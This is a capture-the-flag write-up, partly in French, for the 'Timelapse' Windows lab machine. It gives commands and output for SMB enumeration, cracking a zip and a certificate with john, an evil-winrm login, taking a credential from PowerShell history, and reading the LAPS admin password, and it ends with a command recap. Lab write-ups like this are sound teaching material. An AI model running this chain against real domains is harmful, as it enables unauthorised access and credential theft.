# Writeup Timelapse - Windows

## Nmap

```shell
┌──(kali㉿kali)-[~/htb/machine/timelapse]
└─$ nmap -sV -sC 10.129.227.113 -oA timelapse -p-
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-31 15:32 +0100
Nmap scan report for 10.129.227.113
Host is up (0.024s latency).
Not shown: 65517 filtered tcp ports (no-response)
PORT      STATE SERVICE           VERSION
53/tcp    open  domain            Simple DNS Plus
88/tcp    open  kerberos-sec      Microsoft Windows Kerberos (server time: 2026-12-31 22:34:41Z)
135/tcp   open  msrpc             Microsoft Windows RPC
139/tcp   open  netbios-ssn       Microsoft Windows netbios-ssn
389/tcp   open  ldap              Microsoft Windows Active Directory LDAP (Domain: timelapse.htb, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ldapssl?
3268/tcp  open  ldap              Microsoft Windows Active Directory LDAP (Domain: timelapse.htb, Site: Default-First-Site-Name)
3269/tcp  open  globalcatLDAPssl?
5986/tcp  open  ssl/http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_ssl-date: 2026-12-31T22:35:51+00:00; +8h00m00s from scanner time.
|_http-title: Not Found
| tls-alpn: 
|   h2
|_  http/1.1
| ssl-cert: Subject: commonName=dc01.timelapse.htb
| Not valid before: 2021-10-25T14:05:29
|_Not valid after:  2022-10-25T14:25:29
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf            .NET Message Framing
49667/tcp open  msrpc             Microsoft Windows RPC
49673/tcp open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
49674/tcp open  msrpc             Microsoft Windows RPC
49692/tcp open  msrpc             Microsoft Windows RPC
49724/tcp open  msrpc             Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
|_clock-skew: mean: 7h59m59s, deviation: 0s, median: 7h59m59s
| smb2-time: 
|   date: 2026-12-31T22:35:32
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 219.45 seconds
```

## Hosts
```shell
┌──(kali㉿kali)-[~/htb/machine/timelapse]
└─$ echo "10.129.227.113 dc01.timelapse.htb" | sudo tee -a /etc/hosts
```

## smbclient

```shell
┌──(kali㉿kali)-[~/htb/machine/timelapse]
└─$ smbclient --list 10.129.227.113 --no-pass

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	NETLOGON        Disk      Logon server share 
	Shares          Disk      
	SYSVOL          Disk      Logon server share 
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.129.227.113 failed (Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

```shell
┌──(kali㉿kali)-[~/htb/machine/timelapse]
└─$ smbclient //10.129.227.113/Shares --no-pass -c 'ls' 
  .                                   D        0  Mon Oct 25 17:39:15 2021
  ..                                  D        0  Mon Oct 25 17:39:15 2021
  Dev                                 D        0  Mon Oct 25 21:40:06 2021
  HelpDesk                            D        0  Mon Oct 25 17:48:42 2021

		6367231 blocks of size 4096. 1336479 blocks available
```

```shell
┌──(kali㉿kali)-[~/htb/machine/timelapse]
└─$ mkdir timelapse_smb && cd timelapse_smb
┌──(kali㉿kali)-[~/htb/machine/timelapse/timelapse_smb]
└─$ smbclient //10.129.227.113/Shares --no-pass -c 'recurse ON; prompt OFF; mget *'
getting file \Dev\winrm_backup.zip of size 2611 as Dev/winrm_backup.zip (27.7 KiloBytes/sec) (average 27.7 KiloBytes/sec)
getting file \HelpDesk\LAPS.x64.msi of size 1118208 as HelpDesk/LAPS.x64.msi (4385.5 KiloBytes/sec) (average 3209.8 KiloBytes/sec)
getting file \HelpDesk\LAPS_Datasheet.docx of size 104422 as HelpDesk/LAPS_Datasheet.docx (1084.8 KiloBytes/sec) (average 2750.6 KiloBytes/sec)
getting file \HelpDesk\LAPS_OperationsGuide.docx of size 641378 as HelpDesk/LAPS_OperationsGuide.docx (5853.7 KiloBytes/sec) (average 3363.2 KiloBytes/sec)
getting file \HelpDesk\LAPS_TechnicalSpecification.docx of size 72683 as HelpDesk/LAPS_TechnicalSpecification.docx (724.3 KiloBytes/sec) (average 2959.1 KiloBytes/sec)

┌──(kali㉿kali)-[~/htb/machine/timelapse/timelapse_smb]
└─$ find . -type f -ls
  4330544    628 -rw-r--r--   1 kali     kali       641378 Dec 31 16:05 ./HelpDesk/LAPS_OperationsGuide.docx
  4330545     72 -rw-r--r--   1 kali     kali        72683 Dec 31 16:05 ./HelpDesk/LAPS_TechnicalSpecification.docx
  4330542   1092 -rw-r--r--   1 kali     kali      1118208 Dec 31 16:05 ./HelpDesk/LAPS.x64.msi
  4330543    104 -rw-r--r--   1 kali     kali       104422 Dec 31 16:05 ./HelpDesk/LAPS_Datasheet.docx
  4330541      4 -rw-r--r--   1 kali     kali         2611 Dec 31 16:05 ./Dev/winrm_backup.zip

┌──(kali㉿kali)-[~/htb/machine/timelapse/timelapse_smb]
└─$ tree          
.
├── Dev
│   └── winrm_backup.zip
└── HelpDesk
    ├── LAPS_Datasheet.docx
    ├── LAPS_OperationsGuide.docx
    ├── LAPS_TechnicalSpecification.docx
    └── LAPS.x64.msi
3 directories, 5 files
```

## winrm_backup.zip

```shell
┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ unzip winrm_backup.zip 
Archive:  winrm_backup.zip
[winrm_backup.zip] legacyy_dev_auth.pfx password: 
   skipping: legacyy_dev_auth.pfx    incorrect password
```

### zip2john

```shell
┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ zip2john winrm_backup.zip 
ver 2.0 efh 5455 efh 7875 winrm_backup.zip/legacyy_dev_auth.pfx PKZIP Encr: TS_chk, cmplen=2405, decmplen=2555, crc=12EC5683 ts=72AA cs=72aa type=8
winrm_backup.zip/legacyy_dev_auth.pfx:$pkzip$1*1*2*0*965*9fb*12ec5683*0*4e*8*965*72aa*1a84b40ec6b[SNIP]
pkzip$:legacyy_dev_auth.pfx:winrm_backup.zip::winrm_backup.zip
Note: It is normal for some outputs to be very large

┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ zip2john winrm_backup.zip >> zip_hash.txt
ver 2.0 efh 5455 efh 7875 winrm_backup.zip/legacyy_dev_auth.pfx PKZIP Encr: TS_chk, cmplen=2405, decmplen=2555, crc=12EC5683 ts=72AA cs=72aa type=8
Note: It is normal for some outputs to be very large
```
### john
```shell
┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt zip_hash.txt    
Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 8 OpenMP threads
Note: Passwords longer than 21 [worst case UTF-8] to 63 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
supremelegacy    (winrm_backup.zip/legacyy_dev_auth.pfx)     
1g 0:00:00:00 DONE (2026-12-31 16:10) 5.882g/s 20431Kp/s 20431Kc/s 20431KC/s suzyqzb..superkebab
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```
```
supremelegacy
```
```shell
┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ unzip winrm_backup.zip     
Archive:  winrm_backup.zip
[winrm_backup.zip] legacyy_dev_auth.pfx password: 
  inflating: legacyy_dev_auth.pfx
```

## legacyy_dev_auth.pfx

Le pfx est protégé par mot de passe également
```shell
┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ openssl pkcs12 -info -in legacyy_dev_auth.pfx -noout
Enter Import Password:
MAC: sha1, Iteration 2000
MAC length: 20, salt length: 20
Mac verify error: invalid password?

┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ openssl pkcs12 -in legacyy_dev_auth.pfx -noout -passin pass: 
Mac verify error: invalid password?
```
### pfx2john
```shell
┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ pfx2john legacyy_dev_auth.pfx > pfx_hash.txt
```
### john
```shell
┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt pfx_hash.txt 
Using default input encoding: UTF-8
Loaded 1 password hash (pfx, (.pfx, .p12) [PKCS#12 PBE (SHA1/SHA2) 256/256 AVX2 8x])
Cost 1 (iteration count) is 2000 for all loaded hashes
Cost 2 (mac-type [1:SHA1 224:SHA224 256:SHA256 384:SHA384 512:SHA512]) is 1 for all loaded hashes
Will run 8 OpenMP threads
Note: Passwords longer than 16 [worst case UTF-8] to 48 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
thuglegacy       (legacyy_dev_auth.pfx)     
1g 0:00:00:26 DONE (2026-12-31 16:19) 0.03726g/s 120407p/s 120407c/s 120407C/s thumper1990..thsco04
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

### openssl export cert + key
```shell
┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ openssl pkcs12 -in legacyy_dev_auth.pfx -out cert.pem -clcerts -nokeys
Enter Import Password:


┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ openssl pkcs12 -in legacyy_dev_auth.pfx -out key.pem -nocerts -nodes
Enter Import Password:

┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ la *.pem     
-rw------- 1 kali kali 1.3K Dec 31 16:28 cert.pem
-rw------- 1 kali kali 2.0K Dec 31 16:24 key.pem
```

## FootHold evil-winrm
```shell
┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ evil-winrm -i 10.129.227.113 -c cert.pem -k key.pem -S

Info: Connection successful
*Evil-WinRM* PS C:\Users\legacyy\Documents>
```

## user flag
```shell
*Evil-WinRM* PS C:\Users\legacyy\Desktop> ls


    Directory: C:\Users\legacyy\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/31/2026   2:28 PM             34 user.txt
```

```shell
*Evil-WinRM* PS C:\Users\legacyy\Desktop> whoami
timelapse\legacyy
```

```shell
*Evil-WinRM* PS C:\Users\legacyy\Desktop> ls $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```
```shell
*Evil-WinRM* PS C:\Users\legacyy\Desktop> cat $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
whoami
ipconfig /all
netstat -ano |select-string LIST
$so = New-PSSessionOption -SkipCACheck -SkipCNCheck -SkipRevocationCheck
$p = ConvertTo-SecureString '[SNIP]' -AsPlainText -Force
$c = New-Object System.Management.Automation.PSCredential ('svc_deploy', $p)
invoke-command -computername localhost -credential $c -port 5986 -usessl -
SessionOption $so -scriptblock {whoami}
get-aduser -filter * -properties *
exit
```
```
svc_deploy
[SNIP]
```

## user svc_deploy

```shell
*Evil-WinRM* PS C:\Users\legacyy\Documents> net user svc_deploy
User name                    svc_deploy
Full Name                    svc_deploy
Comment
User's comment
Country/region code          000 (System Default)
Account active               Yes
Account expires              Never

Password last set            10/25/2021 11:12:37 AM
Password expires             Never
Password changeable          10/26/2021 11:12:37 AM
Password required            Yes
User may change password     Yes

Workstations allowed         All
Logon script
User profile
Home directory
Last logon                   10/25/2021 11:25:53 AM

Logon hours allowed          All

Local Group Memberships      *Remote Management Use
Global Group memberships     *LAPS_Readers         *Domain Users
The command completed successfully.
```

### connection avec svc_deploy

```shell
┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/Dev]
└─$ evil-winrm -i 10.129.9.219 -u svc_deploy -p '[SNIP]' -S
*Evil-WinRM* PS C:\Users\svc_deploy\Documents> whoami
timelapse\svc_deploy
```

## PrivEsc - LAPS

https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-technical-reference#mslaps-password
https://exploitnotes.org/exploit/windows/active-directory/laps#using-get-adcomputer

```shell
*Evil-WinRM* PS C:\Users\svc_deploy\Documents> Get-ADComputer -Identity 'dc01' -property 'ms-mcs-admpwd'


DistinguishedName : CN=DC01,OU=Domain Controllers,DC=timelapse,DC=htb
DNSHostName       : dc01.timelapse.htb
Enabled           : True
ms-mcs-admpwd     : [SNIP]
Name              : DC01
ObjectClass       : computer
ObjectGUID        : 6e10b102-6936-41aa-bb98-bed624c9b98f
SamAccountName    : DC01$
SID               : S-1-5-21-671920749-559770252-3318990721-1000
UserPrincipalName :
```
```shell
*Evil-WinRM* PS C:\Users\svc_deploy\Documents> Get-ADComputer -Identity "dc01" -Properties ms-Mcs-AdmPwd | Select-Object Name, ms-Mcs-AdmPwd

Name ms-Mcs-AdmPwd
---- -------------
DC01 [SNIP]
```
### Root flag

```shell
┌──(kali㉿kali)-[~/…/machine/timelapse/timelapse_smb/HelpDesk]
└─$ evil-winrm -i 10.129.9.219 -u administrator -p '[SNIP]' -S
*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
timelapse\administrator
```
Le flag n'est pas sur le compte administrateur, il est sur le compte TRX.  
```shell
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir
*Evil-WinRM* PS C:\Users\Administrator\Desktop> 
*Evil-WinRM* PS C:\Users\TRX\Desktop> dir


    Directory: C:\Users\TRX\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/31/2026   4:17 PM             34 root.txt
```

## Recap des commandes

### user_flag
```shell
nmap -sV -sC 10.129.227.113 -oA timelapse -p-
echo "10.129.227.113 dc01.timelapse.htb" | sudo tee -a /etc/hosts
smbclient --list 10.129.227.113 --no-pass
smbclient //10.129.227.113/Shares --no-pass -c 'ls' 
mkdir timelapse_smb && cd timelapse_smb
smbclient //10.129.227.113/Shares --no-pass -c 'recurse ON; prompt OFF; mget *'
zip2john winrm_backup.zip >> zip_hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt zip_hash.txt  
openssl pkcs12 -info -in legacyy_dev_auth.pfx -noout
pfx2john legacyy_dev_auth.pfx > pfx_hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt pfx_hash.txt
openssl pkcs12 -in legacyy_dev_auth.pfx -out cert.pem -clcerts -nokeys
openssl pkcs12 -in legacyy_dev_auth.pfx -out key.pem -nocerts -nodes
evil-winrm -i 10.129.227.113 -c cert.pem -k key.pem -S 
```
### root_flag
```shell
ls $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
net user svc_deploy
evil-winrm -i 10.129.9.219 -u svc_deploy -p '[SNIP]' -S
Get-ADComputer -Identity 'dc01' -property 'ms-mcs-admpwd'
evil-winrm -i 10.129.9.219 -u administrator -p '[SNIP]' -S
```